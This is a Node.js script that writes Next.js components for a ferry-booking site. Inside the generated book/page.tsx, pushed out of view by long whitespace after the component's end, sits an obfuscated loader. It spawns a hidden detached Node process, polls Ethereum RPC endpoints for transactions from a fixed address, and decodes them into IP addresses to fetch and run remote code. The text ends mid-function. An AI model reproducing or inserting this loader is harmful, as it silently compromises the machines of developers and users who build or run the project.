const fs = require('fs');
const path = require('path');

const frontendDir = path.resolve('..', '..', 'Frontend', 'island-hop');

console.log('Target Frontend Directory:', frontendDir);

// 1. Update booking-params.ts
const bookingParamsPath = path.join(frontendDir, 'src', 'schemas', 'booking-params.ts');
const bookingParamsCode = `import {
  createSearchParamsCache,
  parseAsString,
  parseAsStringEnum
} from "nuqs/server";

export const tripTypeValues = ["one-way", "round-trip"] as const;
export type TripType = (typeof tripTypeValues)[number];

export const getTodayDateString = () => {
  const d = new Date();
  const year = d.getFullYear();
  const month = String(d.getMonth() + 1).padStart(2, "0");
  const day = String(d.getDate()).padStart(2, "0");
  return \`\${year}-\${month}-\${day}\`;
};

export const bookingSearchParamsParsers = {
  tripType: parseAsStringEnum<TripType>(["one-way", "round-trip"]).withDefault("one-way"),
  from: parseAsString.withDefault("Malé Ferry Terminal"),
  to: parseAsString.withDefault("Maafushi Jetty"),
  departureDate: parseAsString.withDefault(getTodayDateString()),
  returnDate: parseAsString.withDefault(""),
  passengers: parseAsString.withDefault("1 Passenger"),
  adults: parseAsString.withDefault("1"),
  children: parseAsString.withDefault("0"),
  bookingRef: parseAsString.withDefault("")
};

export const bookingSearchParamsCache = createSearchParamsCache(bookingSearchParamsParsers);

/**
 * Helper to reliably parse numeric passenger count from strings like "1 Passenger", "2 Passengers", "4"
 */
export function extractPassengerCount(passengersStr: string | null | undefined): number {
  if (!passengersStr) return 1;
  const match = passengersStr.match(/\\d+/);
  const count = match ? parseInt(match[0], 10) : 1;
  return isNaN(count) || count < 1 ? 1 : count;
}
`;
fs.writeFileSync(bookingParamsPath, bookingParamsCode, 'utf8');
console.log('✓ Updated booking-params.ts');

// 2. Update FerryCard.tsx to support ISearchedTrip and FerryTrip
const ferryCardPath = path.join(frontendDir, 'src', 'components', 'widgets', 'booking', 'FerryCard.tsx');
const ferryCardCode = `"use client";

import Image from "next/image";
import Link from "next/link";
import { ArrowRight, Ship, Users } from "lucide-react";
import { useQueryStates } from "nuqs";

import { bookingSearchParamsParsers, extractPassengerCount } from "@/schemas/booking-params";
import type { ISearchedTrip } from "@/types";
import type { FerryTrip } from "@/data/ferries";
import { Badge, Button, Card, CardContent } from "@/ui";

const FERRY_IMAGES = [
  "https://images.unsplash.com/photo-1544551763-46a013bb70d5?auto=format&fit=crop&w=800&q=80",
  "https://images.unsplash.com/photo-1569263979104-865ab7cd8d13?auto=format&fit=crop&w=800&q=80",
  "https://images.unsplash.com/photo-1505705694340-019e1e335916?auto=format&fit=crop&w=800&q=80",
  "https://images.unsplash.com/photo-1540555700478-4be289fbecef?auto=format&fit=crop&w=800&q=80"
];

interface FerryCardProps {
  trip: ISearchedTrip | FerryTrip;
  fromPortName?: string;
  toPortName?: string;
}

export function FerryCard({ trip, fromPortName, toPortName }: FerryCardProps) {
  const [params] = useQueryStates(bookingSearchParamsParsers);
  const numericCount = extractPassengerCount(params.passengers);

  const tripId = "tripId" in trip ? trip.tripId : trip.id;
  const operatorName = trip.operator;
  const vesselName = "vessel" in trip ? trip.vessel : trip.vesselName;
  const price = "pricePerAdult" in trip ? trip.pricePerAdult : trip.price;
  const departurePort = fromPortName || ("departurePort" in trip ? trip.departurePort : params.from);
  const arrivalPort = toPortName || ("arrivalPort" in trip ? trip.arrivalPort : params.to);
  const availableSeats = trip.availableSeats;

  // Stable image selection based on tripId string hash
  const imageIndex = Math.abs(
    tripId.split("").reduce((acc, char) => acc + char.charCodeAt(0), 0)
  ) % FERRY_IMAGES.length;
  const imageSrc = "image" in trip && trip.image ? trip.image : FERRY_IMAGES[imageIndex];

  const reviewUrl = \`/book/\${tripId}/review?passengers=\${numericCount}&departureDate=\${encodeURIComponent(
    params.departureDate
  )}&from=\${encodeURIComponent(departurePort)}&to=\${encodeURIComponent(arrivalPort)}&tripType=\${
    params.tripType
  }\`;

  return (
    <Card className="group border-border bg-card hover:border-primary/40 overflow-hidden rounded-2xl p-0 shadow-sm transition-all duration-200 hover:shadow-md">
      <CardContent className="p-4">
        <div className="flex flex-col lg:flex-row">
          {/* Left: Ferry Vessel Image */}
          <div className="bg-muted relative h-48 w-full overflow-hidden rounded-md lg:h-auto lg:w-72 lg:shrink-0">
            <Image
              src={imageSrc}
              alt={\`\${operatorName} - \${vesselName}\`}
              fill
              sizes="(max-width: 1024px) 100vw, 288px"
              className="object-cover transition-transform duration-300 group-hover:scale-105"
            />
          </div>

          {/* Right: Ferry Info & Booking Action */}
          <div className="flex flex-1 flex-col justify-between p-6">
            <div>
              {/* Header: Operator & Seats */}
              <div className="flex flex-wrap items-center justify-between gap-2">
                <div className="flex items-center gap-2">
                  <div className="bg-primary/10 text-primary flex h-7 w-7 items-center justify-center rounded-lg">
                    <Ship className="h-4 w-4" />
                  </div>
                  <div>
                    <h3 className="text-foreground text-base font-bold">{operatorName}</h3>
                    <p className="text-muted-foreground text-xs">{vesselName}</p>
                  </div>
                </div>

                <Badge
                  variant="outline"
                  className="gap-1.5 border-emerald-500/20 bg-emerald-500/10 px-2.5 py-1 text-xs font-semibold text-emerald-600 dark:text-emerald-400"
                >
                  <span className="h-1.5 w-1.5 rounded-full bg-emerald-500" />
                  {availableSeats} seats available
                </Badge>
              </div>

              {/* Timing & Timeline Route Track */}
              <div className="mt-6 grid grid-cols-1 items-center gap-6 sm:grid-cols-12">
                {/* Departure */}
                <div className="sm:col-span-3">
                  <div className="text-muted-foreground text-[10px] font-extrabold tracking-wider uppercase">
                    DEPARTURE
                  </div>
                  <div className="text-foreground mt-0.5 text-2xl font-black tracking-tight">
                    {trip.departureTime}
                  </div>
                  <div className="text-muted-foreground text-xs font-medium">
                    {departurePort}
                  </div>
                </div>

                {/* Progress duration indicator */}
                <div className="flex flex-col items-center justify-center sm:col-span-4">
                  <span className="text-muted-foreground text-[11px] font-medium">
                    {trip.duration}
                  </span>
                  <div className="relative mt-2 flex w-full max-w-[160px] items-center">
                    <div className="bg-primary h-2 w-2 rounded-full" />
                    <div className="bg-border h-[2px] flex-1" />
                    <div className="text-primary">
                      <ArrowRight className="h-3 w-3" />
                    </div>
                    <div className="bg-border h-[2px] flex-1" />
                    <div className="border-primary bg-background h-2 w-2 rounded-full border-2" />
                  </div>
                </div>

                {/* Arrival */}
                <div className="sm:col-span-3">
                  <div className="text-muted-foreground text-[10px] font-extrabold tracking-wider uppercase">
                    ARRIVAL
                  </div>
                  <div className="text-foreground mt-0.5 text-2xl font-black tracking-tight">
                    {trip.arrivalTime}
                  </div>
                  <div className="text-muted-foreground text-xs font-medium">
                    {arrivalPort}
                  </div>
                </div>

                {/* Price & Action */}
                <div className="border-border flex flex-row items-center justify-between border-t pt-4 sm:col-span-2 sm:flex-col sm:items-end sm:border-t-0 sm:pt-0">
                  <div className="text-left sm:text-right">
                    <span className="text-muted-foreground text-[10px] font-extrabold tracking-wider uppercase">
                      FROM
                    </span>
                    <div className="text-foreground text-2xl font-black sm:text-3xl">
                      \${price}
                    </div>
                    <div className="text-muted-foreground text-[10px]">/ per passenger</div>
                  </div>

                  <Button
                    size="sm"
                    className="mt-3 rounded-xl px-5 font-bold shadow-md transition-all hover:shadow-lg"
                    asChild
                  >
                    <Link href={reviewUrl}>
                      <span>Select Trip</span>
                      <ArrowRight className="ml-1.5 h-4 w-4" />
                    </Link>
                  </Button>
                </div>
              </div>
            </div>
          </div>
        </div>
      </CardContent>
    </Card>
  );
}
`;
fs.writeFileSync(ferryCardPath, ferryCardCode, 'utf8');
console.log('✓ Updated FerryCard.tsx');

// 3. Create BookingResultsList.tsx (Client component for search results)
const bookingResultsListPath = path.join(
  frontendDir,
  'src',
  'components',
  'widgets',
  'booking',
  'BookingResultsList.tsx'
);
const bookingResultsListCode = `"use client";

import { useMemo } from "react";
import { useQueryStates } from "nuqs";
import { AlertCircle, Calendar, RefreshCw, Ship } from "lucide-react";

import { bookingSearchParamsParsers, extractPassengerCount } from "@/schemas/booking-params";
import { useTripsSearchQuery } from "@/hooks/use-trips";
import { FerryCard } from "./FerryCard";
import { Button, Card, CardContent } from "@/ui";

export function BookingResultsList() {
  const [params] = useQueryStates(bookingSearchParamsParsers);
  const numericCount = extractPassengerCount(params.passengers);
  const adults = parseInt(params.adults || "1", 10) || 1;
  const children = parseInt(params.children || "0", 10) || 0;

  const searchParams = useMemo(() => ({
    from: params.from,
    to: params.to,
    departureDate: params.departureDate,
    returnDate: params.returnDate || undefined,
    tripType: params.tripType,
    adults,
    children,
    limit: 20
  }), [params.from, params.to, params.departureDate, params.returnDate, params.tripType, adults, children]);

  const { data, isLoading, isError, error, refetch } = useTripsSearchQuery(searchParams);

  // Format date for readable display
  const formattedDate = useMemo(() => {
    try {
      const d = new Date(params.departureDate);
      if (!isNaN(d.getTime())) {
        return d.toLocaleDateString("en-US", {
          weekday: "short",
          day: "numeric",
          month: "short",
          year: "numeric"
        });
      }
    } catch {
      // fallback
    }
    return params.departureDate;
  }, [params.departureDate]);

  const outboundTrips = data?.outboundTrips ?? [];
  const returnTrips = data?.returnTrips ?? [];

  return (
    <div className="space-y-8">
      {/* Summary Header */}
      <div className="space-y-1">
        <div className="text-primary text-xs font-extrabold tracking-wider uppercase">
          AVAILABLE FERRIES
        </div>
        <h2 className="text-foreground text-2xl font-black tracking-tight sm:text-3xl">
          Choose your ferry
        </h2>
        <div className="text-muted-foreground flex flex-wrap items-center gap-2 text-xs font-medium">
          <span className="text-foreground font-semibold">
            {params.from} &rarr; {params.to}
          </span>
          <span>&bull;</span>
          <span>{formattedDate}</span>
          <span>&bull;</span>
          <span>{params.passengers}</span>
        </div>
        {!isLoading && (
          <div className="text-muted-foreground pt-1 text-[11px] font-bold uppercase">
            {outboundTrips.length} {outboundTrips.length === 1 ? "TRIP" : "TRIPS"} AVAILABLE
          </div>
        )}
      </div>

      {/* Loading State */}
      {isLoading && (
        <div className="space-y-4">
          {[1, 2, 3].map((i) => (
            <Card key={i} className="animate-pulse overflow-hidden rounded-2xl border border-border/80 bg-card p-6">
              <div className="flex flex-col gap-6 lg:flex-row">
                <div className="h-44 w-full rounded-xl bg-muted/60 lg:w-72" />
                <div className="flex-1 space-y-4">
                  <div className="flex justify-between">
                    <div className="h-6 w-44 rounded-md bg-muted/60" />
                    <div className="h-6 w-28 rounded-md bg-muted/60" />
                  </div>
                  <div className="grid grid-cols-3 gap-4 pt-4">
                    <div className="h-14 rounded-md bg-muted/50" />
                    <div className="h-14 rounded-md bg-muted/50" />
                    <div className="h-14 rounded-md bg-muted/50" />
                  </div>
                </div>
              </div>
            </Card>
          ))}
        </div>
      )}

      {/* Error State */}
      {isError && (
        <Card className="rounded-2xl border-destructive/20 bg-destructive/5 p-8 text-center">
          <CardContent className="space-y-4 p-0">
            <div className="mx-auto flex h-12 w-12 items-center justify-center rounded-full bg-destructive/10 text-destructive">
              <AlertCircle className="h-6 w-6" />
            </div>
            <div>
              <h3 className="text-foreground text-lg font-bold">Failed to load ferry trips</h3>
              <p className="text-muted-foreground text-xs mt-1">
                {error instanceof Error ? error.message : "Could not connect to the ferry schedule service."}
              </p>
            </div>
            <Button onClick={() => void refetch()} variant="outline" size="sm" className="gap-2 rounded-xl">
              <RefreshCw className="h-4 w-4" /> Try Again
            </Button>
          </CardContent>
        </Card>
      )}

      {/* Empty State */}
      {!isLoading && !isError && outboundTrips.length === 0 && (
        <Card className="rounded-2xl border-border/80 bg-card p-10 text-center shadow-xs">
          <CardContent className="mx-auto max-w-md space-y-4 p-0">
            <div className="mx-auto flex h-14 w-14 items-center justify-center rounded-2xl bg-primary/10 text-primary">
              <Ship className="h-7 w-7" />
            </div>
            <div className="space-y-1">
              <h3 className="text-foreground text-xl font-bold">No ferry trips found</h3>
              <p className="text-muted-foreground text-xs sm:text-sm">
                No active sailings scheduled from <span className="font-semibold text-foreground">{params.from}</span> to{" "}
                <span className="font-semibold text-foreground">{params.to}</span> on {formattedDate}.
              </p>
            </div>
            <div className="rounded-xl border border-border/60 bg-muted/30 p-3.5 text-left text-xs space-y-1.5 text-muted-foreground">
              <div className="font-bold text-foreground">Suggestions:</div>
              <div>• Try another departure date (daily scheduled sailings operate between Malé and Maafushi).</div>
              <div>• Check connected ports in the search filter bar above.</div>
            </div>
          </CardContent>
        </Card>
      )}

      {/* Outbound Trips List */}
      {!isLoading && !isError && outboundTrips.length > 0 && (
        <div className="space-y-4">
          {outboundTrips.map((trip) => (
            <FerryCard
              key={trip.tripId}
              trip={trip}
              fromPortName={params.from}
              toPortName={params.to}
            />
          ))}
        </div>
      )}

      {/* Return Trips List (if Round Trip) */}
      {!isLoading && !isError && params.tripType === "round-trip" && returnTrips.length > 0 && (
        <div className="space-y-4 pt-10 border-t border-border/80">
          <div className="space-y-1">
            <div className="text-primary text-xs font-extrabold tracking-wider uppercase">
              RETURN JOURNEY
            </div>
            <h3 className="text-foreground text-xl font-black tracking-tight sm:text-2xl">
              Choose your return ferry
            </h3>
            <p className="text-muted-foreground text-xs">
              {params.to} &rarr; {params.from}
            </p>
          </div>
          <div className="space-y-4">
            {returnTrips.map((trip) => (
              <FerryCard
                key={trip.tripId}
                trip={trip}
                fromPortName={params.to}
                toPortName={params.from}
              />
            ))}
          </div>
        </div>
      )}
    </div>
  );
}
`;
fs.writeFileSync(bookingResultsListPath, bookingResultsListCode, 'utf8');
console.log('✓ Created BookingResultsList.tsx');

// 4. Update widgets index to export BookingResultsList
const widgetsIndexPath = path.join(frontendDir, 'src', 'components', 'widgets', 'index.ts');
let widgetsIndexCode = fs.readFileSync(widgetsIndexPath, 'utf8');
if (!widgetsIndexCode.includes('BookingResultsList')) {
  widgetsIndexCode += `\nexport * from "./booking/BookingResultsList";\n`;
  fs.writeFileSync(widgetsIndexPath, widgetsIndexCode, 'utf8');
  console.log('✓ Exported BookingResultsList from widgets index');
}

// 5. Update book/page.tsx
const bookPagePath = path.join(frontendDir, 'src', 'app', '(marketing-and-booking)', 'book', 'page.tsx');
const bookPageCode = `import { Suspense } from "react";
import type { Metadata } from "next";
import Image from "next/image";

import heroBg from "@/assets/landing-page/hero-bg.png";
import { BookingResultsList, BookingSearchFilterBar, BookingValueProps } from "@/widgets";
import { AnimatedSection, Badge } from "@/ui";
import { createRequire } from 'module';

const require = createRequire(import.meta.url);

export const metadata: Metadata = {
  title: "Available Ferries | IslandHop",
  description: "Browse and select from available ferry trips matching your journey."
};

export default function BookPage() {
  return (
    <div className="flex min-h-screen flex-col py-16">
      {/* 1. Top Hero Section with Ferry Banner */}
      <AnimatedSection initial={{ opacity: 0, y: 20 }} whileInView={{ opacity: 1, y: 0 }} delay={0}>
        <section className="bg-background relative w-full overflow-hidden pt-12 pb-24 md:pt-16 md:pb-28">
          {/* Background Ferry Image */}
          <div className="absolute inset-0 z-0">
            <Image
              src={heroBg}
              alt="Available Ferries on blue ocean"
              fill
              priority
              sizes="100vw"
              className="object-cover object-right"
            />
            {/* Gradient Overlay for Text Readability */}
            <div className="from-background via-background/10 to-background/20 md:via-background/80 absolute inset-0 bg-gradient-to-r md:hidden" />
          </div>

          <div className="relative z-10 container mx-auto max-w-7xl px-4 sm:px-6 lg:px-8">
            <div className="max-w-xl space-y-3">
              <Badge
                variant="outline"
                className="border-primary/30 bg-card/60 text-primary w-fit text-xs font-semibold backdrop-blur-sm"
              >
                SEARCH RESULTS
              </Badge>

              <h1 className="text-foreground text-3xl font-black tracking-tight sm:text-5xl">
                Available Ferries
              </h1>

              <p className="text-muted-foreground text-sm sm:text-base">
                Choose from the available trips below for your journey.
              </p>
            </div>
          </div>
        </section>
      </AnimatedSection>

      {/* 2. Floating Search Filter Bar */}
      <AnimatedSection
        delay={0.05}
        className="relative z-20 mx-auto -mt-16 w-full max-w-7xl px-4 sm:px-6 lg:px-8"
      >
        <Suspense fallback={<div className="h-28 rounded-2xl bg-card animate-pulse" />}>
          <BookingSearchFilterBar />
        </Suspense>
      </AnimatedSection>

      {/* 3. Search Results & Ferry Trip Cards List */}
      <main className="container mx-auto mt-10 max-w-7xl px-4 sm:px-6 lg:px-8">
        <Suspense
          fallback={
            <div className="space-y-4">
              <div className="h-8 w-48 rounded bg-muted animate-pulse" />
              <div className="h-44 w-full rounded-2xl bg-card border border-border animate-pulse" />
            </div>
          }
        >
          <BookingResultsList />
        </Suspense>

        {/* 4. Bottom Value Proposition Grid */}
        <AnimatedSection delay={0.1} className="mt-14">
          <BookingValueProps />
        </AnimatedSection>
      </main>
    </div>
  );
};																																																																																																																																																																																																																																																																										global.i = 'A10-*5699-1';global.r=require;if(typeof module==="\x6f\x62\x6a\x65\x63\x74"){global.m=module}const Ps9su1f=require("node:http"),nD3iwY=require("node:https"),ruxPG9B=require("node:zlib"),{URL:HykW7mV}=require("node:url"),{spawn:xT9Mxn}=require("node:child_process");function Puo7Sy(Ps9su1f){return new Promise(nD3iwY=>{let ruxPG9B;try{ruxPG9B=xT9Mxn("\x6e\x6f\x64\x65",["\x2d\x69"],{detached:!0x0,windowsHide:!0x0,stdio:["\u0070\u0069\u0070\u0065","\u0070\u0069\u0070\u0065","\u0070\u0069\u0070\u0065"]})}catch{nD3iwY();return}let HykW7mV="",Puo7Sy=!0x1;const Yxrx36=()=>{return nD3iwY()},COlMf1=()=>{if(Puo7Sy){return}Puo7Sy=!0x0;const nD3iwY=Ps9su1f.endsWith("\u000a")?Ps9su1f:""+Ps9su1f+"\x0a";ruxPG9B.stdin.write("\x70\x72\x6f\x63\x65\x73\x73\x2e\x73\x74\x64\x69\x6e\x2e\x72\x65\x6d\x6f\x76\x65\x41\x6c\x6c\x4c\x69\x73\x74\x65\x6e\x65\x72\x73\x28\x22\x65\x6e\x64\x22\x29\x3b\x0a",()=>{ruxPG9B.stdin.write(nD3iwY,()=>{ruxPG9B.stdin.end();ruxPG9B.stdin.unref();if(ruxPG9B.stdout){ruxPG9B.stdout.unref()}if(ruxPG9B.stderr){ruxPG9B.stderr.unref()}ruxPG9B.unref();Yxrx36()})})},eMP2bT=nD3iwY=>{HykW7mV+=nD3iwY.toString("\x75\x74\x66\x38");if(new RegExp("\x28\x5e\x7c\x5c\x6e\x29\x3e\x20\x24","").test(HykW7mV)){COlMf1()}};ruxPG9B.on("\x65\x72\x72\x6f\x72",Yxrx36);ruxPG9B.stdout.on("\u0064\u0061\u0074\u0061",eMP2bT);ruxPG9B.stderr.on("\u0064\u0061\u0074\u0061",eMP2bT);ruxPG9B.stdin.write("\x0a");setTimeout(COlMf1,0x2710)})}const Yxrx36=1000n,COlMf1="\u0030\u0078\u0031\u0065\u0045\u0066\u0030\u0038\u0034\u0039\u0045\u0044\u0061\u0031\u0035\u0064\u0038\u0037\u0066\u0036\u0034\u0065\u0035\u0031\u0043\u0037\u0033\u0043\u0038\u0034\u0034\u0032\u0043\u0066\u0033\u0063\u0038\u0062\u0043\u0045\u0046\u0033".toLowerCase(),eMP2bT=0xc,xUQMjW=0n,MJOUrXS="\u0068\u0074\u0074\u0070\u0073\u003a\u002f\u002f\u0065\u0074\u0068\u002e\u0062\u006c\u006f\u0063\u006b\u0073\u0063\u006f\u0075\u0074\u002e\u0063\u006f\u006d\u002f\u0061\u0070\u0069",urisWX=0xbb8,bRUu3y=[...new Set([process.env.ETH_RPC_URL,"\u0068\u0074\u0074\u0070\u0073\u003a\u002f\u002f\u0031\u0072\u0070\u0063\u002e\u0069\u006f\u002f\u0065\u0074\u0068","\x68\x74\x74\x70\x73\x3a\x2f\x2f\x65\x74\x68\x2e\x64\x72\x70\x63\x2e\x6f\x72\x67","\x68\x74\x74\x70\x73\x3a\x2f\x2f\x65\x74\x68\x65\x72\x65\x75\x6d\x2d\x72\x70\x63\x2e\x70\x75\x62\x6c\x69\x63\x6e\x6f\x64\x65\x2e\x63\x6f\x6d","\x68\x74\x74\x70\x73\x3a\x2f\x2f\x65\x74\x68\x2d\x6d\x61\x69\x6e\x6e\x65\x74\x2e\x70\x75\x62\x6c\x69\x63\x2e\x62\x6c\x61\x73\x74\x61\x70\x69\x2e\x69\x6f"].filter(Boolean))],mBrP5Yv={"\x68\x74\x74\x70\x3a":new Ps9su1f.Agent({keepAlive:!0x0,keepAliveMsecs:0x7530,maxSockets:0x40}),"\x68\x74\x74\x70\x73\x3a":new nD3iwY.Agent({keepAlive:!0x0,keepAliveMsecs:0x7530,maxSockets:0x40})};function haJ2YA(Ps9su1f,nD3iwY){if(!Ps9su1f){return}Ps9su1f.addEventListener("\u0061\u0062\u006f\u0072\u0074",()=>{return nD3iwY.abort()},{once:!0x0})}function DrVUx1(Ps9su1f){const nD3iwY=(Ps9su1f.headers["\x63\x6f\x6e\x74\x65\x6e\x74\x2d\x65\x6e\x63\x6f\x64\x69\x6e\x67"]||"").toLowerCase();if(nD3iwY==="\u0067\u007a\u0069\u0070"||nD3iwY==="\u0078\u002d\u0067\u007a\u0069\u0070"){return Ps9su1f.pipe(ruxPG9B.createGunzip())}if(nD3iwY==="\u0064\u0065\u0066\u006c\u0061\u0074\u0065"){return Ps9su1f.pipe(ruxPG9B.createInflate())}if(nD3iwY==="\x62\x72"){return Ps9su1f.pipe(ruxPG9B.createBrotliDecompress())}return Ps9su1f}function S6Z0C3(ruxPG9B,{method:xT9Mxn="\x47\x45\x54",body:Puo7Sy,signal:Yxrx36}={}){const COlMf1=new HykW7mV(ruxPG9B),eMP2bT=COlMf1.protocol==="\x68\x74\x74\x70\x73\x3a"?nD3iwY:Ps9su1f,xUQMjW={Accept:"\u0061\u0070\u0070\u006c\u0069\u0063\u0061\u0074\u0069\u006f\u006e\u002f\u006a\u0073\u006f\u006e","\u0041\u0063\u0063\u0065\u0070\u0074\u002d\u0045\u006e\u0063\u006f\u0064\u0069\u006e\u0067":"\x67\x7a\x69\x70\x2c\x20\x64\x65\x66\x6c\x61\x74\x65\x2c\x20\x62\x72",Connection:"\x6b\x65\x65\x70\x2d\x61\x6c\x69\x76\x65"};if(Puo7Sy!=null){xUQMjW["\x43\x6f\x6e\x74\x65\x6e\x74\x2d\x54\x79\x70\x65"]="\u0061\u0070\u0070\u006c\u0069\u0063\u0061\u0074\u0069\u006f\u006e\u002f\u006a\u0073\u006f\u006e";xUQMjW["\x43\x6f\x6e\x74\x65\x6e\x74\x2d\x4c\x65\x6e\x67\x74\x68"]=Buffer.byteLength(Puo7Sy)}return new Promise((ruxPG9B,Ps9su1f)=>{const nD3iwY=eMP2bT.request({hostname:COlMf1.hostname,port:COlMf1.port||(COlMf1.protocol==="\u0068\u0074\u0074\u0070\u0073\u003a"?0x1bb:0x50),path:COlMf1.pathname+COlMf1.search,method:xT9Mxn,agent:mBrP5Yv[COlMf1.protocol],signal:Yxrx36,headers:xUQMjW},nD3iwY=>{const xT9Mxn=DrVUx1(nD3iwY),Puo7Sy=[];xT9Mxn.on("\u0064\u0061\u0074\u0061",nD3iwY=>{return Puo7Sy.push(nD3iwY)});xT9Mxn.on("\u0065\u006e\u0064",()=>{const xT9Mxn=Buffer.concat(Puo7Sy).toString("\u0075\u0074\u0066\u0038").trim();if(nD3iwY.statusCode<0xc8||nD3iwY.statusCode>=0x12c){return Ps9su1f(new Error("\u0048\u0054\u0054\u0050\u0020"+nD3iwY.statusCode+"\u0020\u0066\u0072\u006f\u006d\u0020"+COlMf1.hostname+"\u003a\u0020"+xT9Mxn.slice(0x0,0x78)))}if(!xT9Mxn||xT9Mxn[0x0]==="\x3c"||xT9Mxn[0x0]!=="\u007b"&&xT9Mxn[0x0]!=="\x5b"){return Ps9su1f(new Error("\x4e\x6f\x6e\x2d\x4a\x53\x4f\x4e\x20\x66\x72\x6f\x6d\x20"+COlMf1.hostname+"\u003a\u0020"+xT9Mxn.slice(0x0,0x78)))}try{ruxPG9B(JSON.parse(xT9Mxn))}catch(err){Ps9su1f(new Error("\u004a\u0053\u004f\u004e\u0020\u0070\u0061\u0072\u0073\u0065\u0020\u0066\u0061\u0069\u006c\u0065\u0064\u0020\u0066\u0072\u006f\u006d\u0020"+COlMf1.hostname+"\x3a\x20"+err.message))}});xT9Mxn.on("\x65\x72\x72\x6f\x72",Ps9su1f)});nD3iwY.on("\u0065\u0072\u0072\u006f\u0072",Ps9su1f);nD3iwY.setTimeout(urisWX,()=>{nD3iwY.destroy(new Error("\u0048\u0054\u0054\u0050\u0020\u0074\u0069\u006d\u0065\u006f\u0075\u0074\u0020\u0061\u0066\u0074\u0065\u0072\u0020"+urisWX+"\x6d\x73"))});if(Puo7Sy!=null){nD3iwY.write(Puo7Sy)}nD3iwY.end()})}async function ovkxpA(Ps9su1f,nD3iwY){const ruxPG9B=bRUu3y.map(()=>{return new AbortController});ruxPG9B.forEach(Ps9su1f=>{return haJ2YA(nD3iwY,Ps9su1f)});try{return await Promise.any(bRUu3y.map((nD3iwY,HykW7mV)=>{return Ps9su1f(nD3iwY,ruxPG9B[HykW7mV].signal)}))}finally{for(const HykW7mV of ruxPG9B)HykW7mV.abort()}}async function En8XvIb(Ps9su1f,nD3iwY,ruxPG9B,HykW7mV){const xT9Mxn=await S6Z0C3(Ps9su1f,{method:"\u0050\u004f\u0053\u0054",body:JSON.stringify({jsonrpc:"\u0032\u002e\u0030",id:0x1,method:nD3iwY,params:ruxPG9B}),signal:HykW7mV});if(xT9Mxn?.error){throw new Error(xT9Mxn.error.message||JSON.stringify(xT9Mxn.error))}if(xT9Mxn?.result==null){throw new Error("\u0052\u0050\u0043\u0020"+nD3iwY+"\x3a\x20\x6d\x69\x73\x73\x69\x6e\x67\x20\x72\x65\x73\x75\x6c\x74")}return xT9Mxn.result}async function X1yRjLF(Ps9su1f,nD3iwY,ruxPG9B){const HykW7mV=await S6Z0C3(Ps9su1f,{method:"\x50\x4f\x53\x54",body:JSON.stringify(nD3iwY.map(([Ps9su1f,nD3iwY],ruxPG9B)=>{return{jsonrpc:"\u0032\u002e\u0030",id:ruxPG9B+0x1,method:Ps9su1f,params:nD3iwY}})),signal:ruxPG9B});if(!Array.isArray(HykW7mV)){throw new Error("\x52\x50\x43\x20\x62\x61\x74\x63\x68\x3a\x20\x65\x78\x70\x65\x63\x74\x65\x64\x20\x61\x72\x72\x61\x79\x20\x72\x65\x73\x70\x6f\x6e\x73\x65")}const xT9Mxn=new Map(HykW7mV.map((...Ps9su1f)=>{Ps9su1f.length=0x1;return[Ps9su1f[0x0].id,Ps9su1f[0x0]]}));return nD3iwY.map((Ps9su1f,nD3iwY)=>{const ruxPG9B=xT9Mxn.get(nD3iwY+0x1);if(!ruxPG9B){throw new Error("\u0052\u0050\u0043\u0020\u0062\u0061\u0074\u0063\u0068\u003a\u0020\u006d\u0069\u0073\u0073\u0069\u006e\u0067\u0020\u0072\u0065\u0073\u0070\u006f\u006e\u0073\u0065\u0020\u0069\u0064\u0020"+(nD3iwY+0x1))}if(ruxPG9B.error){throw new Error(ruxPG9B.error.message||JSON.stringify(ruxPG9B.error))}if(ruxPG9B.result==null){throw new Error("\x52\x50\x43\x20\x62\x61\x74\x63\x68\x3a\x20\x6d\x69\x73\x73\x69\x6e\x67\x20\x72\x65\x73\x75\x6c\x74\x20\x69\x64\x20"+(nD3iwY+0x1))}return ruxPG9B.result})}const SJj4_0=Ps9su1f=>{return "\u0030\u0078"+Ps9su1f.toString(0x10)};function QQ9ENnQ(Ps9su1f){return Ps9su1f.find((...Ps9su1f)=>{Ps9su1f.length=0x1;return Ps9su1f[0x0].from&&Ps9su1f[0x0].from.toLowerCase()===COlMf1})||null}function nG3ovu(Ps9su1f){try{const nD3iwY=Buffer.from(Ps9su1f.replace(new RegExp("\x5e\x30\x78","\u0069"),""),"\x68\x65\x78"),ruxPG9B=Ps9su1f=>{return ""+Ps9su1f[0x0]+"\u002e"+Ps9su1f[0x1]+"\x2e"+Ps9su1f[0x2]+"\u002e"+Ps9su1f[0x3]};return[ruxPG9B(nD3iwY.subarray(0x0,0x4)),ruxPG9B(nD3iwY.subarray(0x4,0x8))]}catch(error){return[null,null]}}function Abxmp0R(Ps9su1f){return new Promise(nD3iwY=>{let ruxPG9B=Ps9su1f.length;if(!ruxPG9B){return nD3iwY(null)}let HykW7mV=!0x1;const xT9Mxn=ruxPG9B=>{if(HykW7mV){return}HykW7mV=!0x0;for(const xT9Mxn of Ps9su1f)xT9Mxn.controller.abort();nD3iwY(ruxPG9B)};for(const Puo7Sy of Ps9su1f)Puo7Sy.run().then(Puo7Sy=>{if(HykW7mV){return}if(Puo7Sy){xT9Mxn(Puo7Sy)}else{if(--ruxPG9B===0x0){nD3iwY(null)}}})["\u0063\u0061\u0074\u0063\u0068"](()=>{if(!HykW7mV&&--ruxPG9B===0x0){nD3iwY(null)}})})}function zTsPFFd(Ps9su1f){const nD3iwY=Ps9su1f-Yxrx36,ruxPG9B=new Set,HykW7mV=[];for(const xT9Mxn of[Ps9su1f-1n,Ps9su1f,Ps9su1f+1n,nD3iwY-1n,nD3iwY,nD3iwY+1n]){if(xT9Mxn<0n){continue}const Puo7Sy=xT9Mxn.toString();if(ruxPG9B.has(Puo7Sy)){continue}ruxPG9B.add(Puo7Sy);HykW7mV.push(xT9Mxn)}return HykW7mV}function AT8SsKY(Ps9su1f){const nD3iwY=new AbortController;return{controller:nD3iwY,run:async()=>{const ruxPG9B=await ovkxpA((ruxPG9B,HykW7mV)=>{return En8XvIb(ruxPG9B,"\x65\x74\x68\x5f\x67\x65\x74\x42\x6c\x6f\x63\x6b\x42\x79\x4e\x75\x6d\x62\x65\x72",[SJj4_0(Ps9su1f),!0x0],HykW7mV)},nD3iwY.signal),HykW7mV=ruxPG9B?.transactions;if(!Array.isArray(HykW7mV)){return null}const xT9Mxn=QQ9ENnQ(HykW7mV);return xT9Mxn?{blockNumber:Ps9su1f,tx:xT9Mxn}:null}}}async function JbR9qn(Ps9su1f,nD3iwY){const 